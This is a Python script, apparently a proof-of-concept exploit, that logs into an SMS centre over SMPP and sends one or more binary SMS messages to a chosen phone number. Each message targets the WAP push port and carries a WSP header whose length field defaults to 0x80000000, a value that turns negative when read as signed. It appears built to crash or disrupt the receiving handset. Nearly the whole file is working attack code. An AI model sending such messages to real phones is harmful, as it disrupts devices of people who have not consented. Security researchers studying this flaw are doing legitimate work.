import argparse
import socket
import struct
import sys
import time

WAP_PUSH_PORT = 2948
ORIGIN_PORT = 9250

BIND_TRANSMITTER = 0x00000002
BIND_TRANSMITTER_RESP = 0x80000002
SUBMIT_SM = 0x00000004
SUBMIT_SM_RESP = 0x80000004
UNBIND = 0x00000006
UNBIND_RESP = 0x80000006
ENQUIRE_LINK = 0x00000015
ENQUIRE_LINK_RESP = 0x80000015

ESME_ROK = 0


def cstr(s):
    return s.encode() + b"\x00"


def pdu(command_id, sequence, body=b"", status=0):
    length = 16 + len(body)
    return struct.pack(">IIII", length, command_id, status, sequence) + body


def encode_uintvar(value):
    if value == 0:
        return b"\x00"
    groups = []
    v = value
    while v:
        groups.append(v & 0x7F)
        v >>= 7
    groups.reverse()
    return bytes(g if i == len(groups) - 1 else g | 0x80 for i, g in enumerate(groups))


def build_udh(dest_port, origin_port=ORIGIN_PORT):
    ie = bytes([0x05, 0x04,
                (dest_port >> 8) & 0xFF, dest_port & 0xFF,
                (origin_port >> 8) & 0xFF, origin_port & 0xFF])
    return bytes([len(ie)]) + ie


def build_short_message(header_length, dest_port):
    wsp = b"\x01\x06" + encode_uintvar(header_length) + b"\xbe"
    return build_udh(dest_port) + wsp


def bind_transmitter(system_id, password, system_type="",
                     ton=0, npi=0, addr_range="",
                     interface_version=0x34, seq=1):
    body = (
        cstr(system_id) + cstr(password) + cstr(system_type)
        + bytes([interface_version, ton, npi])
        + cstr(addr_range)
    )
    return pdu(BIND_TRANSMITTER, seq, body)


def submit_sm(source, dest, short_message,
              source_ton=5, source_npi=0,
              dest_ton=1, dest_npi=1,
              seq=2):
    esm_class = 0x40
    protocol_id = 0x00
    priority_flag = 0x00
    schedule_delivery = cstr("")
    validity_period = cstr("")
    registered_delivery = 0x00
    replace_if_present = 0x00
    data_coding = 0x04
    sm_default_msg_id = 0x00

    body = (
        cstr(source) + bytes([source_ton, source_npi])
        + cstr(dest) + bytes([dest_ton, dest_npi])
        + bytes([esm_class, protocol_id, priority_flag])
        + schedule_delivery + validity_period
        + bytes([registered_delivery, replace_if_present, data_coding,
                 sm_default_msg_id])
        + bytes([len(short_message)]) + short_message
    )
    return pdu(SUBMIT_SM, seq, body)


def parse_header(data):
    if len(data) < 16:
        raise ValueError("short PDU")
    length, cmd, status, seq = struct.unpack(">IIII", data[:16])
    return length, cmd, status, seq


def recv_pdu(sock):
    head = b""
    while len(head) < 4:
        chunk = sock.recv(4 - len(head))
        if not chunk:
            raise ConnectionError("smsc closed connection")
        head += chunk
    (length,) = struct.unpack(">I", head)
    body = b""
    while len(body) < length - 4:
        chunk = sock.recv(length - 4 - len(body))
        if not chunk:
            raise ConnectionError("smsc closed connection mid-pdu")
        body += chunk
    return head + body


STATUS_TEXT = {
    0x00000000: "ESME_ROK",
    0x0000000D: "ESME_RBINDFAIL",
    0x0000000E: "ESME_RINVPASWD",
    0x0000000F: "ESME_RINVSYSID",
    0x00000045: "ESME_RSUBMITFAIL",
    0x0000000A: "ESME_RINVDSTADR",
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=2775)
    ap.add_argument("--system-id", default="sod")
    ap.add_argument("--password", default="sod")
    ap.add_argument("--system-type", default="")
    ap.add_argument("--source", default="SODTEST")
    ap.add_argument("--to", default="989121234567")
    ap.add_argument("--header-length", default="0x80000000")
    ap.add_argument("--dest-port", type=int, default=WAP_PUSH_PORT)
    ap.add_argument("--count", type=int, default=1)
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    sm = build_short_message(int(args.header_length, 0), args.dest_port)

    print("target          %s:%d" % (args.host, args.port))
    print("source          %s" % args.source)
    print("destination     %s" % args.to)
    print("esm_class       0x40 udhi")
    print("data_coding     0x04 8bit")
    print("short_message   %s (%d octets)" % (sm.hex(" ").upper(), len(sm)))
    print("udh             %s port %d from %d" % (
        sm[:7].hex(" ").upper(), (sm[3] << 8) | sm[4], (sm[5] << 8) | sm[6]))
    print("wsp             %s" % sm[7:].hex(" ").upper())
    hl = int(args.header_length, 0)
    signed = hl - 0x100000000 if hl & 0x80000000 else hl
    print("header_length   0x%08X signed %d" % (hl, signed))

    if args.dry_run:
        bind = bind_transmitter(args.system_id, args.password, args.system_type)
        sub = submit_sm(args.source, args.to, sm)
        print("bind            %s" % bind.hex().upper())
        print("submit          %s" % sub.hex().upper())
        return 0

    with socket.create_connection((args.host, args.port), timeout=args.timeout) as s:
        s.settimeout(args.timeout)

        s.sendall(bind_transmitter(args.system_id, args.password, args.system_type))
        resp = recv_pdu(s)
        _, cmd, status, seq = parse_header(resp)
        if cmd != BIND_TRANSMITTER_RESP or status != ESME_ROK:
            print("bind failed cmd=0x%08X status=0x%08X %s" % (
                cmd, status, STATUS_TEXT.get(status, "unknown")), file=sys.stderr)
            return 2
        print("bind ok")

        for n in range(1, args.count + 1):
            s.sendall(submit_sm(args.source, args.to, sm, seq=100 + n))
            resp = recv_pdu(s)
            _, cmd, status, seq = parse_header(resp)
            if cmd != SUBMIT_SM_RESP:
                print("unexpected response 0x%08X" % cmd, file=sys.stderr)
                return 3
            msg_id = resp[16:].split(b"\x00", 1)[0].decode(errors="replace")
            print("[%d] status 0x%08X %s msg_id=%s" % (
                n, status, STATUS_TEXT.get(status, "unknown"), msg_id))
            if n < args.count:
                time.sleep(1.0)

        s.sendall(pdu(UNBIND, 900))
        try:
            recv_pdu(s)
        except Exception:
            pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
